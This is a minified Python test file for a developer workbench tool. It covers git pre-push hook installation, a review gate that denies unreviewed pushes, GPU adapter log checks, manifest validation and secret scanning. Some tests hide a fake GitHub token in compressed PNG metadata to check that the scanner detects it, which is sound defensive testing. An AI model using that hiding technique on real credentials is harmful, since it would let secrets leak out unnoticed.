 D=tp/'ns.git';_init_bare(D,a);b=c/'code/company/product/game';b.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,a,'init','-q','-b','main',str(b));_setup_repo_cfg(b,D,a);(b/'x.rs').write_text('1\n');_gac(b,a,'c0','x.rs');_push_seed(b,a,'main');(b/'x.rs').write_text('2\n');_gac(b,a,'c1','x.rs');x=tp/'pyhook.ok';_stub(b/_S40,f'#!/usr/bin/env -S python3 -B\nimport os, pathlib, sys\nassert pathlib.Path(__file__).name == "pre-push" and os.path.basename(sys.argv[0]) == "pre-push" and sys.dont_write_bytecode\npathlib.Path({str(x)!r}).write_text("ok")\n');assert _rc0([_lbin(c,_S7),_S38,_S30,str(b)],a);g=_run_t([_lbin(c,_S27)],a).stdout
 with _inproc_env(a):
  v='\n'.join(e.section_triage_and_worktrees({_R0:str(c/'code'),'git_hooks_mode':'repo',_H8:45},None,{},[False],e._Deadline(e.time.perf_counter(),5000.0,deep=True)));_wbcf.write_code_review_marker(_wbcf.git_common_dir(str(b)),_run_t([rg,'-C',str(b),_S41,_J2],a).stdout.strip(),target_commit_oid=_run_t([rg,'-C',str(b),_S41,'HEAD'],a).stdout.strip(),base_oid=_run_t([rg,'-C',str(b),_S41,_S48],a).stdout.strip(),kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer=_A0,round_num=1)
 assert 'company/product/game' in g and _M1 in g and 'UNGATED GLOBAL HOOKS' not in g;assert 'company/product/game' in v and _M1 in v;assert _rc0([rg,'-C',str(b),'push',_S34,'main'],a)and x.is_file()
def test_r50_round2_codex_findings(tmp_path):
 tp=tmp_path;import struct,sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbconf as _wbcf,wbverify as _wbv;cr=_load_script('cr_r50',REPO/'bin'/_S6);z=_load_script('rg_r50',REPO/_F2/_D0);e=_load_script('wbs_r50',REPO/'bin'/_S27);rg=REAL_GIT;b=tp/'sentinel';_g(rg,tp,_ec(tp),'init','-q','-b','main',str(b));_g(rg,b,_ec(tp),_S31,_S50,'s@e.c');_g(rg,b,_ec(tp),_S31,_S52,'S');(b/'s.txt').write_text('V1\n');_gac(b,_ec(tp),'s1','s.txt');(b/'s.txt').write_text('V2\n');_gac(b,_ec(tp),'s2','s.txt');A=_run_t([rg,'-C',str(b),_S41,'HEAD'],_ec(tp)).stdout.strip();p={k:os.environ.get(k)for k in(_K1,'GIT_WORK_TREE')};os.environ[_K1]=str(b/'.git');os.environ['GIT_WORK_TREE']=str(b)
 try:
  c=_ec(tp/'isoh');assert _K1 not in c and 'GIT_WORK_TREE' not in c
  with _inproc_env(c):
   assert _K1 not in os.environ;o=tp/'oth_r';_g(rg,tp,c,'init','-q','-b','main',str(o));_g(rg,o,c,_S31,_S50,'o@e.c');_g(rg,o,c,_S31,_S52,'O');(o/'o.txt').write_text('A\n');_gac(o,c,'o1','o.txt');(o/'o.txt').write_text('B\n');_gac(o,c,'o2','o.txt');_g(rg,o,c,_B8,_A6,_N5)
 finally:
  for k,v in p.items():
   if v is None:os.environ.pop(k,None)
   else:os.environ[k]=v
 assert _run_t([rg,'-C',str(b),_S41,'HEAD'],_ec(tp)).stdout.strip()==A and(b/'s.txt').read_text()=='V2\n' and _run_t([rg,'-C',str(b),'status',_N7],_ec(tp)).stdout=='';h1=tp/'h1';_fast_no_orca(h1);e1=dict(_ec(h1),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');f=tp/'g_ext';f.mkdir();m=tp/'g_ext.ran';_stub(f/_S3,f'#!/bin/sh\necho ok >> {str(m)!r}\nexit 0\n');h1.mkdir(parents=True,exist_ok=True);_g(rg,tp,e1,_S31,_S92,str(h1/_S45),_S2,str(f));B=tp/'un.git';_init_bare(B,e1);g=tp/'outside_unrel';_g(rg,tp,e1,'init','-q','-b','main',str(g));_setup_repo_cfg(g,B,e1);(g/'u').write_text('1');_gac(g,e1,'u','u');C=tp/'ap.git';_init_bare(C,e1);h=h1/'code/app';h.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,e1,'init','-q','-b','main',str(h));_setup_repo_cfg(h,C,e1);(h/'a').write_text('1');_gac(h,e1,'a','a');_g(rg,h,e1,_S31,_S62,'true');H=h1/'orca/workspaces/app/w1';L=h1/'orca/workspaces/app/w2';I=tp/'wh1';J=tp/'wh2';I.mkdir();J.mkdir();H.parent.mkdir(parents=True,exist_ok=True);_g(rg,h,e1,_S58,'add','-q','-b','bw1',str(H),'main');_g(rg,h,e1,_S58,'add','-q','-b','bw2',str(L),'main');_g(rg,H,e1,_S31,_S98,_S2,str(I));_g(rg,L,e1,_S31,_S98,_S2,str(J))
 with _inproc_env(e1):assert _inst.main([_C8,_G3,'repo'])==0
 assert not _wbv._is_our_managed_hook(f/_S3);assert _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(h)/_S3);assert not _wbv._is_our_managed_hook(I/_S3)and not _wbv._is_our_managed_hook(J/_S3)and _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(H)/_S3)and _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(L)/_S3);assert _run_t([rg,'-C',str(h),'push',_S34,'main'],e1).returncode!=0;assert _rc0([rg,'-C',str(g),'push',_S34,'main'],e1)and m.is_file();M=h1/'code/new_ungated';_g(rg,tp,e1,'init','-q','-b','main',str(M))
 with _inproc_env(e1):
  assert _wbv.inspect_repo_local_hooks_fast(M)['ungated_hooks_dir']!='';G='\n'.join(e.section_triage_and_worktrees({_R0:str(h1/'code'),'git_hooks_mode':'repo',_H8:45},None,{},[False],e._Deadline(e.time.perf_counter(),5000.0,deep=False)));assert 'new_ungated' in G and 'UNGATED HOOKS' in G;n=_wbv.resolve_effective_hooks_dir(h);(n/_S3).chmod(0o644);assert _inst.main([_A4,'--read-only'])!=0;(n/_S3).chmod(0o755);assert _inst.main([_A4,'--read-only'])==0;assert _inst.main([_S20])==0
 assert not _wbv._is_our_managed_hook(f/_S3);h2=tp/'h2';_fast_no_orca(h2);e2=dict(_ec(h2),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');D=tp/'rb.git';_init_bare(D,e2);d=h2/'code/rb';d.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,e2,'init','-q','-b','main',str(d));_setup_repo_cfg(d,D,e2);(d/'f').write_text('1');_gac(d,e2,'c','f');s=tp/'orig_pp.ok';_stub(d/_S40,f'#!/bin/sh\necho ok > {str(s)!r}\nexit 0\n')
 with _inproc_env(e2,{_F6:'1'}):assert _inst.main([_C8,_G3,'repo',_S70])!=0
 assert _run_t([rg,'-C',str(d),_S31,_S37,_A3,_S2],e2).returncode!=0;assert _rc0([rg,'-C',str(d),'push',_S34,'main'],e2)and s.is_file();h3=tp/'h3';_fast_no_orca(h3);e3=dict(_ec(h3),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');N=h3/'code/m1';t=h3/'code/m2'
 for rm in(N,t):rm.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,e3,'init','-q','-b','main',str(rm))
 with _inproc_env(e3):assert _inst.main([_C8])==0
 assert _wbv.inspect_global_pre_push_hook(h3)=='';(t/_S65).write_text('lk\n')
 with _inproc_env(e3):assert _inst.main([_C8,_G3,'repo'])!=0
 (t/_S65).unlink()
 with _inproc_env(e3):assert _wbv.inspect_global_pre_push_hook(h3)==''
 E=tp/'up2.git';F=tp/'fk2.git';_init_bare(E,e1);_init_bare(F,e1);a=tp/'fk2';_g(rg,tp,e1,'init','-q','-b','main',str(a));_g(rg,a,e1,_S31,_S50,_B3);_g(rg,a,e1,_S31,_S52,'T');_g(rg,a,e1,_B1,'add','fork',str(F));_g(rg,a,e1,_B1,'add',_E2,str(E));(a/'a.rs').write_text('1\n');_gac(a,e1,'c0','a.rs');_g(rg,a,e1,'push','-q',_E2,'main');_g(rg,a,e1,'push','-q','fork','main');_g(rg,a,e1,_S31,_S97,'base');_g(rg,a,e1,_S21,'-q','-b','feat-fk2',_B6);(a/'a.rs').write_text('unrev\n');_gac(a,e1,'u','a.rs');_g(rg,a,e1,'push','-q','fork','feat-fk2');_g(rg,a,e1,_B8,_A6,_B6);(a/'a.rs').write_text('rev\n');_gac(a,e1,'r','a.rs')
 with _inproc_env(e1):
  _wbcf.write_code_review_marker(_wbcf.git_common_dir(str(a)),_run_t([rg,'-C',str(a),_S41,_J2],e1).stdout.strip(),target_commit_oid=_run_t([rg,'-C',str(a),_S41,'HEAD'],e1).stdout.strip(),base_oid=_run_t([rg,'-C',str(a),_S41,_B6],e1).stdout.strip(),kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer=_A0,round_num=1);i=z.handle({'tool':_P3,_S13:'s50','cwd':str(a),_S36:_S24})
 assert isinstance(i,dict)and i.get('decision')=='deny'and 'fork/feat-fk2' in i.get(_Q6,'');l=(b'\xff\xd8\xff\xdb\x00C\x00'+bytes([8]*64)+b'\xff\xc4\x00\x1f\x00\x00\x01\x05\x01\x01\x01\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x02\x03\x04\x05\x06\x07\x08\t\n\x0b\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00');u=b'\xff\xda\x00\x08\x01\x01\x00\x00?\x00\x7f\xff\xd9';j=b'II*\x00\x08\x00\x00\x00\x01\x00\x12\x01\x03\x00\x01\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00\x00';q=b'\xff\xe1'+struct.pack('>H',2+6+len(j))+b'Exif\x00\x00'+j;r=b'\xff\xe2'+struct.pack('>H',2+14+16)+b'ICC_PROFILE\x00\x01\x01'+(b'DisplayP3       ');w=tp/'rot.jpg';w.write_bytes(l[:2]+q+l[2:]+u);x=tp/'icc.jpg';x.write_bytes(l[:2]+r+l[2:]+u)
 for K in(w,x):
  y=False
  try:cr.prepare_visual_attachments([],[str(K)])
  except ValueError:y=True
  assert y
def test_fast_w1_w2_w3_w4_w6_r51_component_guards(tmp_path):
 tp=tmp_path;import struct,sys as _sys,time as _tm,zlib
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbvault as _wbvault,wbverify as _wbv;o=_load_script('wbr_r51',REPO/'bin'/_S66);i=_load_script('arch_r51',REPO/'bin'/_S14);cr=_load_script('cr_r51',REPO/'bin'/_S6);j=o.extract_selected_adapter_records('INFO bevy_render::renderer: Failed to initialize AdapterInfo { name: "NVIDIA RTX 2000 Ada", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }\nWARN bevy_render::renderer: Falling back after AdapterInfo { name: "NVIDIA RTX 2000 Ada", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }\n');assert j==[]and o.verify_adapter_records(_S51,j)[0]is False
 def _ch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 p='ghp_'+('R'*34);f=tp/'zlab';f.mkdir();(f/'leak.png').write_bytes(b'\x89PNG\r\n\x1a\n'+_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0))+_ch(b'zTXt',b'Comment\x00\x00'+zlib.compress(f'k={p}'.encode()))+_ch(b'IDAT',zlib.compress(b'\x00\x01\x02\x03'))+_ch(b'IEND',b''));q=tp/'vl';(q/_N4).mkdir(parents=True)
 with _inproc_env(_ec(tp),{_S11:str(q),_S0:str(tp/'stl')}):
  assert i.main([str(f),str(q/'Plans/out')])==3 and not(q/'Plans/out').exists()
 e,m,n=_wbvault._parse_start_here_blocks(['### 2026-12-20 follow-up completed 2026-12-27\n','- current instructions\n','### 2026-12-19\n','- old\n'],1);assert e is None and n and 'multiple' in n.lower();g=tp/'user_sk';g.mkdir();(g/_S53).write_text('# User custom\n');k=tp/'sk_link';k.symlink_to(g);assert _inst._verify_skill_dir_managed_for_install(REPO/'skills/cross-review',k,{})is not None;rg=REAL_GIT;r=_ec(tp);mr=tp/'mrepo';_g(rg,tp,r,'init','-q','-b','main',str(mr));_g(rg,mr,r,_S31,_S50,_B3);_g(rg,mr,r,_S31,_S52,'T');(mr/'a.bin').write_bytes(b'1');a=[{'path':'a.bin'}for _ in range(4000)];(mr/'big_glb_manifest.json').write_text(json.dumps({_A5:a}));_gac(mr,r,'big','a.bin','big_glb_manifest.json');t0=_tm.perf_counter();b=_wbv.verify_committed_tree_manifests(str(mr),rev='HEAD',verify_hashes=False,check_disk_hashes=False,timeout=5.0,deadline_mono=t0+0.0001);assert(_tm.perf_counter()-t0)<0.25 and b['timed_out']is True;pf=tp/'p51.md';pf.write_text('# P\n');h=tp/'badn.md';h.write_text('placeholder notes only\n');c=tp/'goodn.md';c.write_text('- codex:F1: Fixed.\n- codex:F2: Rejected with evidence.\n')
 with _inproc_env(_ec(tp),{_S0:str(tp/'crs51')}):
  cr.write_marker([str(pf)],_A0,'plan','Verdict: ISSUES\n### Major\n- Finding one at a.py:1\n- Finding two at b.py:2\n',round_num=1,verdict=_K4,has_blockers=False,opposite_family_ok=True,goal='goal-A',series_id='ser-1');assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(h),goal='goal-A',series_id='ser-1')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(c),goal='goal-A',series_id='ser-2')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(c),goal='goal-A',series_id='ser-1')is True
def test_r51_repo_migration_wrapped_global_and_ext_local_hooks(tmp_path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbverify as _wbv;rg=REAL_GIT;h=tp/'hm';_fast_no_orca(h);e=dict(_ec(h),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');ug=tp/'ug';ug.mkdir();_stub(ug/_S3,'#!/bin/sh\necho USER_GLOB_51\n');h.mkdir(parents=True,exist_ok=True);_g(rg,tp,e,_S31,_S92,str(h/_S45),_S2,str(ug));a=tp/'shared_loc';a.mkdir();_stub(a/_S3,'#!/bin/sh\necho SHARED_LOC_51\n');r1=h/'code/r1';r1.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,e,'init','-q','-b','main',str(r1));_g(rg,r1,e,_S31,_S37,_S2,str(a));b=tp/'unrel_outside';_g(rg,tp,e,'init','-q','-b','main',str(b));_g(rg,b,e,_S31,_S37,_S2,str(a));d=tp/'sk_u';d.mkdir();(d/_S53).write_text('# Custom\n')
 with _inproc_env(e):assert _inst.main([_C8])==0
 assert _wbv._is_active_managed_pre_push(ug/_S3)and(ug/_S8).is_file()
 with _inproc_env(e,{_F6:'1'}):assert _inst.main([_C8,_G3,'repo',_S70])!=0
 assert _wbv._is_active_managed_pre_push(ug/_S3)and(ug/_S8).is_file()
 with _inproc_env(e):assert _inst.main([_C8,_G3,'repo'])==0
 assert not _wbv._is_our_managed_hook(a/_S3)and 'SHARED_LOC_51' in(a/_S3).read_text();assert _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(r1)/_S3);c=h/_S68;c.unlink();c.symlink_to(d)
 with _inproc_env(e):
  assert _inst.main([_C8])!=0 and os.readlink(c)==str(d);assert _inst.main([_S20])==0 and c.is_symlink()and os.readlink(c)==str(d)
def test_fast_w1_w2_w3_w4_w7_r52_round2_fixes(tmp_path):
 tp=tmp_path;import struct,sys as _sys,zlib
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbconf as _wbcf,wbverify as _wbv;C=_load_script('wbr_r52',REPO/'bin'/_S66);cr=_load_script('cr_r52',REPO/'bin'/_S6)
 def _ch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 ih=_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0));y=_ch(b'IDAT',zlib.compress(b'\x00\x01\x02\x03'));ie=_ch(b'IEND',b'');n=zlib.compress(b'clean text payload for truncation check');f=b'\x89PNG\r\n\x1a\n'+ih+_ch(b'zTXt',b'Comment\x00\x00'+n[:-3])+y+ie;g=b'\x89PNG\r\n\x1a\n'+ih+_ch(b'iTXt',b'Comment\x00\x01\x00\x00\x00'+n+b'GARBAGE')+y+ie;e=b'\x89PNG\r\n\x1a\n'+ih+y
 for bp in(f,g,e):
  assert _wbcf.scan_png_compressed_chunks_secrets(bp,'t52')is not None
 r=C.extract_selected_adapter_records('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } fallback SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan\n');assert not C.verify_adapter_records(_S51,r)[0];b=C.extract_selected_adapter_records('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan }\nWARN bevy_render::renderer: Device lost on AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan }; falling back\n');assert not C.verify_adapter_records(_S51,b)[0];pf=tp/'p52.md';pf.write_text('# Plan\n');s=tp/'ndup.md';s.write_text('AcceptedAccepted\ncodex:F1: Fixed and accepted.\n');z=tp/'nok.md';z.write_text('codex:F1: Fixed hook rollback.\ncodex:F2: Rejected with benchmark proof.\n')
 with _inproc_env(_ec(tp),{_S0:str(tp/'crs52')}):
  cr.write_marker([str(pf)],_A0,'plan','Verdict: ISSUES\n### Blocker\nProse blocker paragraph without bullet.\n\n### Major\n- Second major bullet at a.py:2\n',round_num=1,verdict=_K4,has_blockers=True,opposite_family_ok=True,goal='goal-52',series_id='s52');assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(s),goal='goal-52',series_id='s52')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(z),goal='goal-OTHER',series_id='s52')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(z),goal='goal-52',series_id='s52')is True
 A=tp/'hsk';u=tp/'lab52';(u/_K7).mkdir(parents=True);(u/_K7/_S53).write_text('# Lab skill\n');i=tp/'cust_lab_sk';i.mkdir();(i/_S53).write_text('# Custom lab override\n');j=A/'.agents/skills/factorio-2-1-api';j.parent.mkdir(parents=True,exist_ok=True);j.symlink_to(i);(A/_S47).parent.mkdir(parents=True,exist_ok=True);(A/_S47).write_text(json.dumps({_Q4:[str(j)],'skill_links':{str(j):str(u/_K7)}}))
 with _inproc_env(_ec(A),{'FACTORIO_AGENT_LAB_DIR':str(u)}):
  o=False
  try:_inst._validate_install_destination_roots()
  except RuntimeError:o=True
  assert o and os.readlink(j)==str(i)
 rg=REAL_GIT;D=_ec(tp);sr=tp/'srepo';_g(rg,tp,D,'init','-q','-b','main',str(sr));_g(rg,sr,D,_S31,_S50,_B3);_g(rg,sr,D,_S31,_S52,'T');E='ghp_'+('W'*34);k=b'\x89PNG\r\n\x1a\n'+ih+_ch(b'zTXt',b'Comment\x00\x00'+zlib.compress(f'secret={E}'.encode()))+y+ie;(sr/'s.png').write_bytes(k);_gac(sr,D,'c1','s.png');v=_run_t([rg,'-C',str(sr),_S41,'HEAD'],D).stdout.strip();(sr/'s.png').unlink();(sr/_H4).write_text('ok\n');_gac(sr,D,'c2','-A');F=_run_t([rg,'-C',str(sr),_S41,'HEAD'],D).stdout.strip()
 with _inproc_env(D,{_S0:str(tp/'crs_png')}):
  _,B,_=cr._clean_blob_cache_state();m=_run_t([rg,'-C',str(sr),_S41,f'{v}:s.png'],D).stdout.strip();p=tp/'crs_png/cross-review/clean-blobs-v1.json';p.parent.mkdir(parents=True,exist_ok=True);p.write_text(json.dumps({'ver':B,'oids':[m]}));assert cr.scan_commit_range_secrets(str(sr),'',F)is not None
 (sr/'a.bin').write_bytes(b'A');w='41'*32;import hashlib as _hl;w=_hl.sha256(b'A').hexdigest();c=[{'path':'a.bin',_Q5:w}for _ in range(120)];(sr/_S55).write_text(json.dumps({_A5:c}));_gac(sr,D,'c3','a.bin',_S55);orig_rb=_wbv._read_blobs_batched;orig_pc=_wbv.time.perf_counter;expired_after_read=[False]
 def _fake_pc():return(orig_pc()+100.0)if expired_after_read[0]else orig_pc()
 def _rb_then_expire(*a,**kw):
  b=orig_rb(*a,**kw);expired_after_read[0]=True;return b
 _wbv._read_blobs_batched=_rb_then_expire;_wbv.time.perf_counter=_fake_pc
 try:
  q=_wbv.verify_committed_tree_manifests(str(sr),rev='HEAD',verify_hashes=False,deadline_mono=orig_pc()+10.0)
 finally:
  _wbv._read_blobs_batched=orig_rb;_wbv.time.perf_counter=orig_pc
 assert q['timed_out']is True;h=tp/'slow_git_52';h.mkdir();_stub(h/'git',f'#!/bin/sh\nsleep 3\nexec {rg} "$@"\n');_g(rg,sr,D,_S31,_S37,_S2,str(sr/_S79));x=tp/'.config/factorio-workbench/config.json';x.parent.mkdir(parents=True,exist_ok=True);x.write_text(json.dumps({'git_hooks_mode':'repo'}));import time as _tm52
 with _inproc_env(dict(D,PATH=f"{h}:{D['PATH']}")):
  t0=_tm52.perf_counter();hd=_wbv.inspect_repo_local_hooks_fast(sr,timeout=0.03);dt=(_tm52.perf_counter()-t0)*1000.0
 assert dt<200.0 and not hd['indeterminate']and hd['ungated_hooks_dir']!=''
def test_r52_uninstall_global_crash_and_preserved_to_repo_migration(tmp_path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbverify as _wbv;rg=REAL_GIT;h=tp/'hc52';_fast_no_orca(h);e=dict(_ec(h),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');ug=tp/'ug52';ug.mkdir();_stub(ug/_S3,'#!/bin/sh\necho USER_GLOB_52 >&2\nexit 1\n');h.mkdir(parents=True,exist_ok=True);_g(rg,tp,e,_S31,_S92,str(h/_S45),_S2,str(ug));c=tp/'b52.git';_init_bare(c,e);r1=h/'code/r52';r1.parent.mkdir(parents=True,exist_ok=True);_g(rg,tp,e,'init','-q','-b','main',str(r1));_setup_repo_cfg(r1,c,e);(r1/'f.txt').write_text('1\n');_gac(r1,e,'c1','f.txt');_stub(r1/_S40,'#!/bin/sh\necho PRESERVED_LOCAL_ENFORCED_52 >&2\nexit 1\n')
 with _inproc_env(e):assert _inst.main([_C8])==0
 assert _rc0([_lbin(h,_S7),_S38,_S30,str(r1),_S16],e);assert _wbv._is_active_managed_pre_push(ug/_S3)and(ug/_S8).is_file();a=(
  f"import os,sys;sys.path.insert(0,{str(REPO)!r});sys.path.insert(0,{str(REPO/'lib')!r});import install,wbverify;orig=wbverify.uninstall_pre_push_hook_at\n"
  "def _cr(*a,**kw):\n r=orig(*a,**kw)\n if str(a[0]).endswith('ug52'): os._exit(96)\n return r\n"
  "wbverify.uninstall_pre_push_hook_at=_cr\n"
  "install.main(['--symlink','--git-hooks','repo'])\n"
 );d=_run_c([_E8,'-c',a],e);assert d.returncode==96;assert not _wbv._is_our_managed_hook(ug/_S3)
 with _inproc_env(e):assert _inst.main([_A4])!=0
 assert _wbv._is_active_managed_pre_push(ug/_S3)and(ug/_S8).is_file()and 'USER_GLOB_52' in(ug/_S8).read_text()
 with _inproc_env(e):assert _inst.main([_C8,_G3,'repo'])==0
 assert not _wbv._is_our_managed_hook(ug/_S3)and 'USER_GLOB_52' in(ug/_S3).read_text();b=_run_t([rg,'-C',str(r1),'push',_S34,'main'],dict(e,REVIEW_SKIP='t52'));assert b.returncode!=0 and 'PRESERVED_LOCAL_ENFORCED_52' in b.stderr
 with _inproc_env(e):assert _inst.main([_S20])==0
 assert not _wbv._is_our_managed_hook(r1/_S40)and 'PRESERVED_LOCAL_ENFORCED_52' in(r1/_S40).read_text()
def test_fast_w3_adapter_device_loss_without_second_struct(tmp_path):
 b=_load_script('wbr_r53w3',REPO/'bin'/_S66)
 for a in(
  'WARN bevy_render::renderer: Device lost; falling back to software',
  'ERROR wgpu_core::device: Device lost',
  'WARN wgpu_hal::vulkan: Device lost; falling back',
 ):
  c=b.extract_selected_adapter_records('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan }\n'+a+'\n');assert b.verify_adapter_records(_S51,c)[0]is False
def test_fast_w2_r53_r54_archive_manifest_and_global_unmanaged_uninstall(tmp_path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import wbverify as _wbv;sha_a='a'*64
 for bad_doc in(
  {'assets':[{'path':'dup.bin','sha256':sha_a,'bytes':1},{'path':'./dup.bin','sha256':sha_a,'bytes':1}]},
  {'assets':[{'path':'x.bin','sha256':sha_a,'bytes':-1}]},
  {'total_bytes':99,'assets':[{'path':'x.bin','sha256':sha_a,'bytes':1}]},
  {'file_count':2,'assets':[{'path':'x.bin','sha256':sha_a,'bytes':1}]},
  {'total_files':2,'assets':[{'path':'x.bin','sha256':sha_a,'bytes':1}]},
  {'total_files':1,'file_count':2,'assets':[{'path':'x.bin','sha256':sha_a,'bytes':1}]},
 ):
  doc_o,_,errs_o=_wbv.parse_archive_manifest_strict(json.dumps(bad_doc));assert doc_o is None and errs_o
 h_un=tp/'hun53';e_un=_ec(h_un);gdir=_wbv.managed_git_hooks_dir(h_un/_S42);h_un.mkdir(parents=True,exist_ok=True);_wbv.install_global_git_hooks(h_un,h_un/_S42,str(REPO/'bin/wb-git-pre-push'));(gdir/'user_custom_note.txt').write_text('KEEP_USER_HOOK_NOTE\n');_wbv.uninstall_global_git_hooks(h_un,h_un/_S42,{'mode':'global-hooks-path','hooks_dir':str(gdir)});assert _run_t([REAL_GIT,_S31,_S92,str(h_un/_S45),_A3,_S2],e_un).returncode!=0;assert(gdir/'user_custom_note.txt').read_text()=='KEEP_USER_HOOK_NOTE\n'
def test_fast_w1_r53_r54_single_annotate_heading_and_png_srgb_whitelist(tmp_path):
 tp=tmp_path;import struct,sys as _sys,zlib
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 cr=_load_script('cr_r54',REPO/'bin'/_S6)
 pf=tp/'p53.md';pf.write_text('# Plan\n');n_neg=tp/'nneg.md';n_neg.write_text('codex:F1: Not fixed. Still unresolved.\ncodex:F2: Fixed.\nopus:F1: Fixed.\n');n_good=tp/'ngood.md';n_good.write_text('codex:F1: Fixed.\ncodex:F2: Rejected with evidence.\nopus:F1: Accepted and resolved.\n');comb=(
  'Verdict: ISSUES\n\n## Reviewer: codex (1.0s)\nVerdict: ISSUES\n### Major\n- First bullet finding\n\nUnbulleted prose major after bullet.\n\n'
  '## Reviewer: opus [antigravity: claude-opus-5-5-high] (1.2s)\nVerdict: ISSUES\n### Blocker\n- Opus blocker item\n'
 )
 with _inproc_env(_ec(tp),{_S0:str(tp/'crs53')}):
  cr.write_marker([str(pf)],'codex+opus','plan',comb,round_num=1,verdict=_K4,has_blockers=True,opposite_family_ok=True,goal='g53',series_id='s53');saved_md=(tp/'crs53/cross-review/last-review.md').read_text();assert '[codex:F1]' in saved_md and '[codex:F2]' in saved_md and '[opus:F1]' in saved_md;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(n_neg),goal='g53',series_id='s53')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(n_good),goal='g53',series_id='s53',notes_text='codex:F1: Not fixed.\ncodex:F2: Fixed.\nopus:F1: Fixed.\n')is False;assert cr._has_prior_round1_evidence('plan','','',[str(pf)],str(n_good),goal='g53',series_id='s53',notes_text=n_good.read_text())is True
 h_e2e=tp/'he2e';e_e2e=_ec(h_e2e);_stub(h_e2e/_S57,'#!/bin/sh\ncat >/dev/null\nprintf "Verdict: ISSUES\\n### Major: inline heading check\\n- second bullet finding\\n"\n');n_only1=tp/'nonly1.md';n_only1.write_text('codex:F1: Fixed inline heading only.\n');n_both=tp/'nboth.md';n_both.write_text('codex:F1: Fixed inline heading.\ncodex:F2: Fixed second bullet.\n')
 with _inproc_env(e_e2e,{_S0:str(tp/'crs_e2e')}):
  assert cr.main([_S9,_A0,_S32,'plan',_S33,'g-e2e','--file',str(pf),'--round','1'])==0;lat_doc=json.loads((tp/'crs_e2e/cross-review/latest.json').read_text());assert lat_doc['finding_ids']==['codex:F1','codex:F2'];assert cr.main([_S9,_A0,_S32,'plan',_S33,'g-e2e','--file',str(pf),'--round','2',_S84,str(n_only1)])==0;assert json.loads((tp/'crs_e2e/cross-review/latest.json').read_text())['verdict']=='issues';assert cr.main([_S9,_A0,_S32,'plan',_S33,'g-e2e','--file',str(pf),'--round','1'])==0;assert cr.main([_S9,_A0,_S32,'plan',_S33,'g-e2e','--file',str(pf),'--round','2',_S84,str(n_both)])==0;assert json.loads((tp/'crs_e2e/cross-review/latest.json').read_text())['verdict']=='adjudicated_ok'
 def _ch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 ih=_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0));id_ok=_ch(b'IDAT',zlib.compress(b'\x00\x01\x02\x03'));ie=_ch(b'IEND',b'');hit_tr=False
 try:cr._zlib_Bounded(zlib.compress(b'hello')+b'TRAILING_GARBAGE')
 except ValueError:hit_tr=True
